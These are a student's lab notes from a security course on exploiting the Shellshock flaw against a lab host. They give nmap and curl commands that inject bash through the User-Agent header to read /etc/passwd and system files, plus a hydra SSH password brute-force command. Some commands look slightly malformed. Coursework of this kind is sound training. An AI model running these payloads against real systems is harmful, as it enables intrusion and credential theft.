Benjamin Dalton
SEC-335
Spring 2022

### Notes:
* nmap OS detection is too unclear to be used as a single source for OS information, suplement with research on the RPM
* The shellshock vulnerability commands:
> sudo nmap -sV -p 80 --script http-shellshock --script-args uri-/cgi-bin/status,cmd"echo ; echo ; usr/bin/whoami" 10.0.5.23
> curl -H "User-Agent: () { :; }; echo ; /bin/cat /etc/redhat-release" bash -s :'' http://10.0.5.23/cgi-bin/status
> curl -H "User-Agent: () { :; }; echo /bin/cat /etc/passwd" bash -s :'' http://10.0.5.23/cgi-bin/status
> curl -H "User-Agent: () { :; }; echo /bin/cat /sbin/ifconfig" bash -s :'' http://10.0.5.23/cgi-bin/status
* Hydra was another program used during this Lab, a password testing tool for running multiple passwords against a device
> sudo hydra -l <User> -p <Password list> 10.0.5.23 -t 4 ssh
* Video for collecting root-flag.txt: https://drive.google.com/file/d/1rL563a9SiLq6sJI33svS3hU2GoTGaoh4/view?usp=sharing

### Reflection

This lab was one of the heftier labs that was completed this semester, especially in regards to the shellshock vulnerability